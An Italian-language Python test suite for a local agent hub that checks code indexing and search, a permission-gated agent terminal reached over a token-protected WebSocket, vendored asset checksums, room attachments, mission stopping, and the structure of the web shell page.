        self.assertIn("skills", permissions.BY_KEY)
        self.assertEqual(permissions.BY_KEY["skills"].default, permissions.ON)


# ------------------------------------------------------- indice del codice


class TestCodeIndex(unittest.TestCase):
    """L'estrazione dei simboli e la ricerca, senza rete ne' parser."""

    def test_symbols_are_extracted_from_python(self):
        symbols = code_index.extract_symbols(
            "app.py",
            ("import os, sys\ndef saluta(nome):\n    return 'ciao'\nclass Persona:\n    pass\n"),
        )
        names = [(s["kind"], s["name"]) for s in symbols]
        self.assertIn(("import", "os"), names)
        self.assertIn(("import", "sys"), names)
        self.assertIn(("funzione", "saluta"), names)
        self.assertIn(("classe", "Persona"), names)

    def test_symbols_are_extracted_from_typescript(self):
        symbols = code_index.extract_symbols(
            "app.ts",
            (
                "export function leggi(): void {}\n"
                "export interface Voce { id: string }\n"
                "export const LIMITE = 4\n"
            ),
        )
        names = [(s["kind"], s["name"]) for s in symbols]
        self.assertIn(("funzione", "leggi"), names)
        self.assertIn(("interfaccia", "Voce"), names)
        self.assertIn(("variabile", "LIMITE"), names)

    def test_an_unknown_extension_yields_no_symbols(self):
        self.assertEqual(code_index.extract_symbols("note.txt", "def f():\n"), [])

    def test_the_index_finds_definitions_and_prefixes(self):
        index = code_index.CodeIndex()
        index.index_file("lib.py", "def leggi_file(percorso):\n    pass\n")
        index.index_file("lib2.py", "def leggi_config():\n    pass\n")
        self.assertEqual([d["name"] for d in index.definitions("leggi_file")], ["leggi_file"])
        self.assertEqual(
            sorted(s["name"] for s in index.symbols("leggi")),
            ["leggi_config", "leggi_file"],
        )
        self.assertEqual(len(index), 2)

    def test_forgetting_a_file_removes_its_symbols(self):
        index = code_index.CodeIndex()
        index.index_file("a.py", "def uno():\n    pass\n")
        index.index_file("b.py", "def due():\n    pass\n")
        index.forget("a.py")
        self.assertEqual([d["name"] for d in index.definitions("uno")], [])
        self.assertEqual([d["name"] for d in index.definitions("due")], ["due"])

    def test_search_ranks_by_words_and_meaning(self):
        index = code_index.CodeIndex()
        index.index_file("a.py", "def salva_file(percorso):\n    pass\n")
        index.index_file("b.py", "def salva_record():\n    pass\n")
        index.index_file("c.py", "def cucina_pasta():\n    pass\n")
        hits = index.search("salva file")
        self.assertTrue(hits)
        self.assertEqual(hits[0]["name"], "salva_file")


class TestCodeHttp(ServerCase):
    def test_the_code_index_is_queryable_over_http(self):
        self.server_module.HUB.code_index.index_file(
            "main.py", "def saluta():\n    return 'ciao'\n"
        )
        status, body = self.call("GET", "/api/code/definitions?q=saluta")
        self.assertEqual(status, 200)
        self.assertEqual([d["name"] for d in body["definitions"]], ["saluta"])
        status, body = self.call("GET", "/api/code/search?q=saluta")
        self.assertEqual(status, 200)
        self.assertTrue(any(r["name"] == "saluta" for r in body["results"]))

    def test_mentions_are_queryable_over_http(self):
        self.server_module.HUB.code_index.index_file("main.py", "def avvia():\n    pass\n")
        status, body = self.call("GET", "/api/mentions?q=avvia")
        self.assertEqual(status, 200)
        self.assertTrue(any(s["name"] == "avvia" for s in body["symbols"]))

    def test_completion_is_available_over_http(self):
        folder = tempfile.mkdtemp()
        Path(folder, "mod.py").write_text(
            "def apri_file(percorso):\n    with open(percorso) as f:\n        return f.read()\n",
            encoding="utf-8",
        )
        self.call("POST", "/api/settings", {"key": "cartella_progetto", "value": folder})
        try:
            status, body = self.call(
                "POST",
                "/api/complete",
                {
                    "path": "mod.py",
                    "text": "def apri_file(percorso):\n    with open(",
                    "cursor": len("def apri_file(percorso):\n    with open("),
                },
            )
            self.assertEqual(status, 200)
            self.assertIsInstance(body["suggestions"], list)
        finally:
            self.call("POST", "/api/settings", {"key": "cartella_progetto", "value": ""})


# ------------------------------------------------------- terminale (agente)


class TestTerminalAgent(HubCase):
    """Il terminale come strumento dell'agente: parsing, permesso, esecuzione."""

    def test_commands_are_read_out_of_a_terminale_block(self):
        text = "Vado.\n\n```terminale\ncd progetto\npytest -q\n# commento\n```"
        self.assertEqual(terminal.parse(text), ["cd progetto", "pytest -q"])
        self.assertEqual(terminal.parse("niente qui"), [])

    def test_the_protocol_appears_only_when_the_power_is_on(self):
        fake = self.install(FakeProvider())
        agent = self.store.add_agent(name="Operaio")
        self.hub.say_to_agent(agent["id"], "ciao")
        self.assertTrue(_wait_for(lambda: len(fake.calls) == 1))
        self.assertNotIn("terminale con stato", fake.calls[0]["system"])

        self.store.set_setting("cap.terminale", permissions.ON)
        fake2 = self.install(FakeProvider())
        self.hub.say_to_agent(agent["id"], "ancora")
        self.assertTrue(_wait_for(lambda: len(fake2.calls) == 1))
        self.assertIn("terminale con stato", fake2.calls[0]["system"])

    def test_a_command_without_permission_is_refused(self):
        agent = self.store.add_agent(name="Operaio")
        report = self.hub.run_terminal(agent, ["dir"])
        self.assertIn("RIFIUTATO", report)

    def test_a_command_runs_in_the_session_when_allowed(self):
        self.store.set_setting("cap.terminale", permissions.ON)
        # PG0a: senza Docker la sessione e' fuori dal recinto e chiede il suo si'.
        self.store.set_setting("cap.fuori_recinto", permissions.ON)
        agent = self.store.add_agent(name="Operaio")

        class FakeSession:
            def run(self, command, timeout=None):
                return {"output": "ECO:" + command, "closed": False}

        with mock.patch.object(self.hub, "_terminal_for", return_value=FakeSession()):
            report = self.hub.run_terminal(agent, ["dir"])
        self.assertIn("$ dir", report)
        self.assertIn("ECO:dir", report)


class TestTerminalPermission(unittest.TestCase):
    def test_the_terminal_is_a_declared_power_off_by_default(self):
        self.assertIn("terminale", permissions.BY_KEY)
        capability = permissions.BY_KEY["terminale"]
        self.assertEqual(capability.default, permissions.OFF)
        self.assertEqual(capability.danger, 2)
        self.assertTrue(capability.ready)
        self.assertEqual(capability.group, "Strumenti")


class TestTerminalHttp(ServerCase):
    """Il terminale raggiunto come lo raggiunge il browser: un WebSocket."""

    def _open(self, path):
        sock = socket.create_connection(("127.0.0.1", self.port), timeout=10)
        key = base64.b64encode(os.urandom(16)).decode("ascii")
        request = (
            f"GET {path} HTTP/1.1\r\n"
            f"Host: 127.0.0.1:{self.port}\r\n"
            "Upgrade: websocket\r\n"
            "Connection: Upgrade\r\n"
            f"Sec-WebSocket-Key: {key}\r\n"
            "Sec-WebSocket-Version: 13\r\n\r\n"
        )
        sock.sendall(request.encode("utf-8"))
        response = b""
        while b"\r\n\r\n" not in response:
            chunk = sock.recv(1024)
            if not chunk:
                break
            response += chunk
        head, _, _rest = response.partition(b"\r\n\r\n")
        lines = head.decode("utf-8", "replace").split("\r\n")
        headers = {}
        for line in lines[1:]:
            if ":" in line:
                name, value = line.split(":", 1)
                headers[name.strip().lower()] = value.strip()
        return sock, lines[0], headers, key

    def _client_frame(self, opcode, payload=b""):
        mask = os.urandom(4)
        masked = bytes(b ^ mask[i % 4] for i, b in enumerate(payload))
        size = len(payload)
        first = 0x80 | opcode
        if size < 126:
            header = bytes([first, 0x80 | size])
        elif size < 65536:
            header = bytes([first, 0x80 | 126]) + struct.pack(">H", size)
        else:
            header = bytes([first, 0x80 | 127]) + struct.pack(">Q", size)
        return header + mask + masked

    def test_the_handshake_answers_with_the_accept_key(self):
        sock, status, headers, key = self._open("/terminal?token=" + self.server_module.TOKEN)
        self.assertIn("101", status)
        self.assertEqual(headers.get("sec-websocket-accept"), ws.accept_key(key))
        sock.sendall(self._client_frame(ws.OP_CLOSE))
        sock.settimeout(5)
        try:
            sock.recv(4096)
        except (socket.timeout, OSError):
            pass
        sock.close()

    def test_the_terminal_requires_the_token(self):
        sock, status, _headers, _key = self._open("/terminal")
        self.assertIn("403", status)
        sock.close()

    def test_the_vendored_assets_are_served(self):
        for asset, marker in (
            ("/vendor/xterm/xterm.js", b"Terminal"),
            ("/vendor/codemirror/cm6.bundle.js", b"languageFor"),
        ):
            url = f"http://127.0.0.1:{self.port}{asset}"
            with urllib.request.urlopen(url, timeout=10) as response:
                self.assertEqual(response.status, 200)
                self.assertEqual(response.headers["Content-Type"].split(";")[0], "text/javascript")
                self.assertIn(marker, response.read())

    def test_the_vendored_cytoscape_asset_is_served_and_matches_its_provenance(self):
        """T-015/AS-3 (tab Neural Core): cytoscape.js va servito come gli altri
        pacchetti vendorizzati, con LICENSE e checksum coerenti - nessuno sha256
        scritto a mano qui, si ricontrolla quello gia' dichiarato in
        PROVENANCE.txt cosi' un file sostituito senza aggiornare la
        provenienza fa fallire il test invece di passare in silenzio."""
        root = Path(__file__).resolve().parents[1] / "ryzhuk_os" / "web" / "vendor" / "cytoscape"
        provenance = (root / "PROVENANCE.txt").read_text(encoding="utf-8")
        atteso = re.search(r"sha256:\s*([0-9a-f]{64})", provenance)
        self.assertIsNotNone(atteso, "PROVENANCE.txt deve dichiarare uno sha256")
        url = f"http://127.0.0.1:{self.port}/vendor/cytoscape/cytoscape.min.js"
        with urllib.request.urlopen(url, timeout=10) as response:
            self.assertEqual(response.status, 200)
            self.assertEqual(response.headers["Content-Type"].split(";")[0], "text/javascript")
            corpo = response.read()
        self.assertEqual(hashlib.sha256(corpo).hexdigest(), atteso.group(1))
        self.assertIn(b"cytoscape", corpo[:2000].lower())
        for nome in ("LICENSE", "PROVENANCE.txt"):
            self.assertGreater((root / nome).stat().st_size, 100, nome)
        index_html = (
            Path(__file__).resolve().parents[1] / "ryzhuk_os" / "web" / "index.html"
        ).read_text(encoding="utf-8")
        self.assertIn('<script src="/vendor/cytoscape/cytoscape.min.js"></script>', index_html)


# --------------------------------------------- correzioni dalla mappa (1.13.1)


class TestRoomAttachments(HubCase):
    """Un file mandato in una stanza arriva a chi parla, come in chat privata."""

    def test_a_room_member_receives_the_image_of_the_last_operator_message(self):
        fake = self.install(FakeProvider())
        member = self.store.add_agent(name="Occhio")
        room = self.store.add_room("Redazione")
        self.store.set_room_members(room["id"], [member["id"]])
        picture = Path(tempfile.mkdtemp()) / "bozza.png"
        picture.write_bytes(b"\x89PNG\r\n\x1a\n finto")

        def attach(message_id):
            return [
                self.store.add_attachment(
                    message_id,
                    "bozza.png",
                    "image/png",
                    picture.stat().st_size,
                    str(picture),
                )
            ]

        said_now = self.hub.room_say(room["id"], "guardate qui", attach)
        self.assertTrue(said_now.get("ok"))
        rows = self.store.messages("room:" + room["id"])
        self.assertEqual(len(self.store.attachments_of(rows[-1]["id"])), 1)
        self.hub.room_turn(room["id"])
        self.assertTrue(_wait_for(lambda: len(fake.calls) == 1))
        blocks = fake.calls[0]["messages"][-1]["content"]
        self.assertEqual(sum(1 for b in blocks if b.get("image")), 1)
        self.assertTrue(
            said(fake.calls[0]["messages"][-1]).rstrip().endswith("Scrivi il tuo intervento."),
            "la richiesta di parlare resta in fondo",
        )

    def test_a_room_without_attachments_keeps_its_old_prompt(self):
        fake = self.install(FakeProvider())
        member = self.store.add_agent(name="Voce")
        room = self.store.add_room("Salotto")
        self.store.set_room_members(room["id"], [member["id"]])
        self.hub.room_say(room["id"], "ciao")
        self.hub.room_turn(room["id"])
        self.assertTrue(_wait_for(lambda: len(fake.calls) == 1))
        self.assertNotIn("Allegati dell'ultimo messaggio", said(fake.calls[0]["messages"][-1]))


class _BossThatWaits:
    """Un capo che pensa finche' qualcuno non ferma la missione."""

    def __init__(self):
        self.started = threading.Event()
        self.turns = 0

    def __call__(
        self,
        agent,
        secret,
        system,
        messages,
        on_chunk,
        cancelled=lambda: False,
        register=lambda _p: None,
    ):
        self.turns += 1
        self.started.set()
        deadline = time.time() + 10
        while not cancelled() and time.time() < deadline:
            time.sleep(0.02)
        on_chunk(action_block([{"azione": "crea_agente", "nome": "Mai"}]))
        return {"tokensIn": 1, "tokensOut": 1}


class TestMissionStop(MissionCase):
    def test_a_running_mission_stops_at_once_and_says_why(self):
        boss = self.install(_BossThatWaits())
        started = mission_module.start(
            self.store,
            self.hub,
            self.events.append,
            self.boss_agent(),
            "lavoro lungo",
            mission_module.Limits(max_rounds=5),
        )
        mission_id = started["missionId"]
        self.assertTrue(boss.started.wait(5))
        self.assertIn(mission_id, mission_module.running())
        self.assertEqual(mission_module.stop(self.hub, mission_id), {"stopped": mission_id})
        self.assertTrue(_wait_for(lambda: mission_id not in mission_module.running()))
        self.assertEqual(boss.turns, 1, "dopo il fermo il capo non fa altre mosse")
        texts = [m["text"] for m in self.store.messages("mission:" + mission_id)]
        self.assertIn("Missione chiusa: fermata dall'operatore", texts)
        self.assertFalse(any(a["name"] == "Mai" for a in self.store.agents()))
        self.assertTrue(self.store.missions()[0]["closed"])

    def test_stopping_a_mission_that_is_not_running_is_an_error(self):
        self.assertIn("error", mission_module.stop(self.hub, "abcdef123456"))


class TestMapFixesHttp(ServerCase):
    """Le rotte toccate dalle correzioni, viste dal browser."""

    def test_the_snapshot_carries_the_pending_permission_requests(self):
        _, body = self.call("GET", "/api/state")
        self.assertIn("waiting", body)
        self.assertIsInstance(body["waiting"], list)

    def test_a_room_accepts_a_message_made_only_of_attachments(self):
        agent = self.server_module.STORE.add_agent(name="Lettore stanza")
        room = self.server_module.STORE.add_room("Allegati")
        self.server_module.STORE.set_room_members(room["id"], [agent["id"]])
        data = base64.b64encode(b"verbale della riunione").decode("ascii")
        status, body = self.call(
            "POST",
            f"/api/rooms/{room['id']}/say",
            {
                "text": "",
                "attachments": [{"name": "verbale.txt", "mime": "text/plain", "data": data}],
            },
        )
        self.assertEqual(status, 200, body)
        _, listed = self.call("GET", "/api/messages?thread=room:" + room["id"])
        last = listed["messages"][-1]
        self.assertEqual(last["text"], "(vedi allegati)")
        self.assertEqual([a["name"] for a in last["attachments"]], ["verbale.txt"])

    def test_an_empty_room_message_is_still_refused(self):
        room = self.server_module.STORE.add_room("Vuota")
        status, _ = self.call("POST", f"/api/rooms/{room['id']}/say", {"text": ""})
        self.assertEqual(status, 400)

    def test_stopping_a_mission_that_is_not_running_answers_400(self):
        status, body = self.call("POST", "/api/missions/abcdef123456/stop", {})
        self.assertEqual(status, 400)
        self.assertIn("error", body)


class TestMapFixesPage(unittest.TestCase):
    """I difetti trovati con la mappa dell'interfaccia non devono tornare."""

    page = (Path(__file__).resolve().parent.parent / "ryzhuk_os" / "web" / "index.html").read_text(
        encoding="utf-8"
    )

    def test_a_mission_has_its_own_pane_with_stop_and_resume(self):
        self.assertIn("function renderMissionPane(", self.page)
        self.assertIn("/stop`, {})", self.page)
        self.assertIn("selected.kind === 'mission') { renderMissionPane", self.page)

    def test_the_api_token_is_written_after_the_list_is_redrawn(self):
        body = self.page.split("$('kCreate').onclick", 1)[1].split("};", 1)[0]
        self.assertLess(body.index("await apiKeysPanel()"), body.index("$('kOut')"))

    def test_room_messages_carry_the_attachments(self):
        body = self.page.split("async function send()", 1)[1].split("\n}", 1)[0]
        # 3 rami (direttore, agente, stanza): dichiarazione + uso in ciascuno.
        self.assertEqual(body.count("attachments"), 6)

    def test_permission_chips_are_redrawn_with_the_chat_header(self):
        self.assertIn("const inAttesa = new Map()", self.page)
        head = self.page.split("function renderHead()", 1)[1].split("\nfunction ", 1)[0]
        self.assertIn("inAttesa", head)

    def test_closing_any_window_forgets_the_open_comparison(self):
        self.assertIn("confrontoAperto = null; $('modal').classList.add('hidden')", self.page)
        self.assertIn("var confrontoAperto", self.page)

    def test_search_results_open_only_what_has_a_page(self):
        self.assertIn("if (kind === 'confronto') { mostraConfronto(id); return; }", self.page)

    def test_the_workflow_editor_can_unlink_and_stop(self):
        self.assertIn("data-wfunlink", self.page)
        self.assertIn("/api/workflows/runs/' + id + '/stop'", self.page)

    def test_memory_pane_has_no_leftover_handlers(self):
        memory = self.page.split("async function renderMemory(a)", 1)[1].split("\nfunction ", 1)[0]
        self.assertNotIn("saveConnectors", memory)
        self.assertNotIn("saveShell", memory)


# ------------------------------------------------------------ guscio (shell)


class TestShellBase(unittest.TestCase):
    """Legge index.html e ne verifica la struttura del guscio."""

    page = (Path(__file__).resolve().parent.parent / "ryzhuk_os" / "web" / "index.html").read_text(
        encoding="utf-8"
    )


class TestShellStructure(TestShellBase):
    """PAGINE e' coerente con il registro autorevole delle superfici.

    Il menu non tiene piu' una copia delle sezioni: le legge da `/api/surfaces`
    (`surfaces.py`). Queste prove confrontano il guscio con il registro, cosi'
    una pagina che vive solo in `index.html` viene notata.
    """

    def test_the_menu_reads_the_registry_instead_of_a_local_copy(self):
        self.assertIn("caricaSezioni", self.page, "il menu deve caricare il registro")
        self.assertIn("/api/surfaces", self.page, "la fonte deve essere l'API")
        self.assertNotIn(
            "const SEZIONI = [",
            self.page,
            "il guscio non deve tornare a duplicare le sezioni",
        )

    def test_every_page_key_lives_in_a_section(self):
        sez_ids = {s["id"] for s in surfaces.sections()}
        pagine = self.page.split("const PAGINE = {", 1)[1].split("};", 1)[0]
        keys = re.findall(r"'([a-z]+/[a-z]+)':", pagine)
        self.assertEqual(len(keys), 52, "devono esserci 52 pagine")
        for key in keys:
            self.assertIn(key.split("/")[0], sez_ids, f"pagina senza sezione: {key}")

    def test_the_section_pages_are_all_in_pagine(self):
        pagine = self.page.split("const PAGINE = {", 1)[1].split("};", 1)[0]
        for surface in surfaces.surfaces():
            self.assertIn(f"'{surface['id']}':", pagine, f"manca {surface['id']} in PAGINE")

    def test_the_shell_and_the_registry_declare_the_same_pages(self):
        """Nessuna pagina puo' esistere da una parte sola."""
        pagine = self.page.split("const PAGINE = {", 1)[1].split("};", 1)[0]
        nel_guscio = set(re.findall(r"'([a-z]+/[a-z]+)':", pagine))
        nel_registro = {s["id"] for s in surfaces.surfaces()}
        self.assertEqual(nel_guscio - nel_registro, set(), "pagine fuori dal registro")
        self.assertEqual(nel_registro - nel_guscio, set(), "superfici senza pagina")


class TestShellCoversOldButtons(TestShellBase):
    """I 19 pulsanti della vecchia griglia e le 11 schede restano raggiungibili."""

    OLD_BUTTONS = (
        "agentForm",
        "roomForm",
        "missionForm",
        "keyForm",
        "apiKeysPanel",
        "exportPanel",
        "serversPanel",
        "filesPanel",
        "terminalPanel",
        "cercaPanel",
        "codeSearchPanel",
        "comparePanel",
        "orariPanel",
        "modelsPanel",
        "costsPanel",
        "observabilityPanel",
        "knowledgePanel",
        "workflowsPanel",
        "controlPanel",
    )

    TODAY_NAMES = (
        "+ agente",
        "+ stanza",
        "+ missione",
        "chiavi",
        "chiavi api",
        "esporta",
        "connettori",
        "file",
        "terminale",
        "cerca",
        "cerca codice",
        "confronto",
        "orari",
        "modelli",
        "costi e consumi",
        "osservabilita' · tracciato",
        "conoscenza",
        "flussi di lavoro",
        "pannello",
        "generale",
        "agenti",
        "limiti",
        "registro",
        "firmato",
        "codice",
        "materiale",
        "valutazione",
        "tracce",
        "metrica",
        "utenti",
    )

    def test_every_old_button_is_wired_somewhere(self):
        for fn in self.OLD_BUTTONS:
            self.assertIn(fn, self.page, f"{fn} non compare piu' nella pagina")

    def test_old_grid_markup_is_gone(self):
        self.assertNotIn('id="newAgent"', self.page)
        self.assertNotIn('id="openPanel"', self.page)
        self.assertNotIn('<div class="griglia">', self.page)

    def test_the_30_today_names_feed_the_commands(self):
        block = self.page.split("const NOMI_VECCHI = [", 1)[1].split("];", 1)[0]
        for name in self.TODAY_NAMES:
            self.assertIn(name, block, f"{name} manca in NOMI_VECCHI")


class TestShellNoDanglingBindings(TestShellBase):
    """Nessun $('X').onclick punta a un elemento che non esiste piu'."""

    def test_no_binding_references_a_removed_grid_button(self):
        for gone in (
            "newAgent",
            "newRoom",
            "newMission",
            "newKey",
            "showApiKeys",
            "showExport",
            "showServers",
            "showFiles",
            "showTerminal",
            "showSearch",
            "showCodeSearch",
            "showCompare",
            "showOrari",
            "showModels",
            "showCosts",
            "showObs",
            "showKnowledge",
            "showFlows",
            "openPanel",
        ):
            self.assertNotIn(f"$('{gone}').onclick", self.page)


class TestShellKeepsIds(TestShellBase):
    """Gli id che il resto del programma tocca restano nel markup."""

    def test_required_ids_survive(self):
        for ident in (
            "side",
            "thread",
            "msg",
            "pane",
            "chatHead",
            "codaConti",
            "codaLista",
            "codaNuovo",
            "codaPulisci",
            "codaRiduci",
            "modal",
            "sheet",
            "avvisi",
            "totals",
            "expertToggle",
            "ssoBtn",
            "stopBtn",
            "sendBtn",
        ):
            self.assertIn(f'id="{ident}"', self.page, f"manca id={ident}")


class TestShellCrlf(TestShellBase):
    """Il file resta CRLF: nessun \\n senza \\r davanti."""

    def test_no_bare_newlines(self):
        raw = (
            Path(__file__).resolve().parent.parent / "ryzhuk_os" / "web" / "index.html"
        ).read_bytes()
        bare = re.findall(rb"(?<!\r)\n", raw)
        self.assertEqual(bare, [], "index.html contiene fine riga miste")


class TestShellTerminalTeardown(TestShellBase):
    """Il terminale si spegne senza lasciare callback in volo.

    Il difetto vero: chiudendo il pannello (o ricaricando la pagina) i gestori
    del WebSocket chiamavano ``term.write`` su un terminale gia' distrutto, e
    xterm leggeva ``_renderService.dimensions`` su un oggetto smontato. La
    pagina finiva in errore nei test del browser.
    """

    def test_handlers_are_detached_before_closing_the_socket(self):
        blocco = self.page.split("function disposeTerminal()", 1)[1].split("\n}", 1)[0]
        for gestore in (
            "socket.onmessage = null",
            "socket.onerror = null",
            "socket.onclose = null",
        ):
            self.assertIn(gestore, blocco, f"disposeTerminal non stacca: {gestore}")
        self.assertLess(
            blocco.index("socket.close()"),
            blocco.index("t.dispose()"),
            "la socket va chiusa prima di smontare il terminale",
        )

    def test_leaving_the_page_disposes_the_terminal(self):
        self.assertIn("addEventListener('pagehide'", self.page)
        self.assertIn("disposeTerminal()", self.page.split("addEventListener('pagehide'", 1)[1])

    def test_mounting_another_page_disposes_the_terminal_first(self):
        sgancia = self.page.split("const sgancia = () => {", 1)[1].split("\n  };", 1)[0]
        self.assertIn(
            "if (term) disposeTerminal();",
            sgancia,
            "sgancia deve smontare il terminale",
        )
        self.assertLess(
            sgancia.index("disposeTerminal()"),
            sgancia.index("sheet.innerHTML = ''"),
            "il terminale va smontato prima di svuotare #sheet",
        )

    def test_the_terminal_is_not_built_for_a_transient_visit(self):
        """Nascere e morire nello stesso istante lascia callback di xterm in volo."""
        pannello = self.page.split("function terminalPanel()", 1)[1].split("\n}", 1)[0]
        self.assertIn("setTimeout(", pannello, "xterm si deve aprire solo se la pagina resta")
        self.assertNotIn("new Terminal(", pannello, "xterm non nasce dentro terminalPanel")
        self.assertIn("new Terminal(", self.page.split("function apriTerminale()", 1)[1])

    def test_closing_the_panel_cancels_a_pending_terminal(self):
        blocco = self.page.split("function disposeTerminal()", 1)[1].split("\n}", 1)[0]
        self.assertIn("clearTimeout(termTimer)", blocco, "un montaggio in attesa va annullato")

    def test_socket_callbacks_survive_a_disposed_terminal(self):
        handlers = self.page.split("socket.onmessage = (ev) => {", 1)[1].split("};", 1)[0]
        self.assertIn(
            "if (!term) return;",
            handlers,
            "onmessage deve uscire se il terminale e' chiuso",
        )
        onerror = self.page.split("socket.onerror = () => {", 1)[1].split("};", 1)[0]
        self.assertIn("if (term)", onerror, "onerror deve scrivere solo su un terminale vivo")


class TestSnapshotVersion(ServerCase):
    """Lo snapshot porta la versione, per la barra di stato del guscio."""

    def test_state_carries_the_version(self):
        import ryzhuk_os

        status, body = self.call("GET", "/api/state")
        self.assertEqual(status, 200)
        self.assertEqual(body.get("version"), ryzhuk_os.__version__)


class TestCampoPercorsoStatico(unittest.TestCase):
    """T-103: ogni input che chiede un percorso e' un `.campo-percorso` con «Sfoglia…»."""

    page = (Path(__file__).resolve().parent.parent / "ryzhuk_os" / "web" / "index.html").read_text(
        encoding="utf-8"
    )

    # id -> dove vive (tutti gli input di percorso convertiti da T-103)
    CAMPI = {
        "fShellCwd": "Squadra > Agenti (scheda dei comandi)",
        "piRoot": "Progetto > Project Brain (collega un progetto)",
        "nCwd": "Squadra > Nuovo agente terminale",
        "bProfile": "Squadra > Nuovo agente browser",
        "cmRootInput": "Progetto > Code Memory (radice)",
    }

    def _blocco(self, ident: str) -> str:
        """Il markup del `.campo-percorso` che contiene l'input `ident`."""
        alla = self.page.split(f'id="{ident}"', 1)[0]
        inizio = alla.rfind('<div class="campo-percorso"')
        self.assertGreaterEqual(inizio, 0, f"{ident} non sta dentro un .campo-percorso")
        resto = self.page[inizio:]
        return resto.split('<div class="cp-stato"', 1)[0] + '<div class="cp-stato"'

    def test_scegliPercorso_e_definita(self):
        self.assertIn("window.scegliPercorso = function", self.page)
        self.assertIn('<style id="stile-percorso">', self.page)
        self.assertIn('<script id="js-percorso">', self.page)
        for rotta in (
            "/api/fs/places",
            "/api/fs/list",
            "/api/fs/check",
            "/api/fs/mkdir",
        ):
            self.assertIn(rotta, self.page)

    def test_ogni_input_di_percorso_sta_in_un_campo_con_sfoglia(self):
        for ident, dove in self.CAMPI.items():
            with self.subTest(campo=ident, dove=dove):
                blocco = self._blocco(ident)
                self.assertIn(f'<label for="{ident}">', blocco)
                self.assertIn("data-sfoglia", blocco)
                self.assertIn('data-kind="dir"', blocco)
                self.assertIn('autocomplete="off"', blocco)
                self.assertIn(">Sfoglia…</button>", blocco)

    def test_argomenti_del_catalogo_e_impostazioni_usano_il_costruttore(self):
        self.assertIn("campoPercorsoHtml({id: 'cfgarg-' + e.key", self.page)
        self.assertIn("classe: 'cfgarg'", self.page)
        self.assertIn("sezioneCartelleEPercorsi(data.settings)", self.page)
        self.assertIn("PERCORSI_IMPOSTAZIONI[row.key] ? campoImpostazione(row)", self.page)
        self.assertIn("Cartelle e percorsi", self.page)

    def test_le_chiavi_di_percorso_sono_impostazioni_vere(self):
        from ryzhuk_os import permissions

        chiavi = {riga["key"] for riga in permissions.SETTINGS}
        blocco = self.page.split("const PERCORSI_IMPOSTAZIONI = {", 1)[1].split("};", 1)[0]
        dichiarate = set(re.findall(r"^\s+(\w+): \{kind:", blocco, re.M))
        self.assertEqual(
            dichiarate,
            {"cartella_progetto", "code_memory_root", "failure_catalog_path"},
        )
        self.assertLessEqual(dichiarate, chiavi)

    def test_comando_del_server_mcp_ha_inserisci_percorso(self):
        self.assertIn('data-inserisci-percorso="svCmd"', self.page)
        self.assertIn(">Inserisci percorso…</button>", self.page)

    def test_il_selettore_e_accessibile(self):
        js = self.page.split('<script id="js-percorso">', 1)[1].split("</script>", 1)[0]
        for atteso in (
            'role="dialog"',
            'aria-modal="true"',
            "aria-labelledby",
            "'Escape'",
            "'Tab'",
            "aria-pressed",
        ):
            self.assertIn(atteso, js)
        for vietato in ("window.prompt", "prompt(", "confirm(", "alert("):
            self.assertNotIn(vietato, js, "nel selettore niente finestre native")


if __name__ == "__main__":
    unittest.main(verbosity=2)
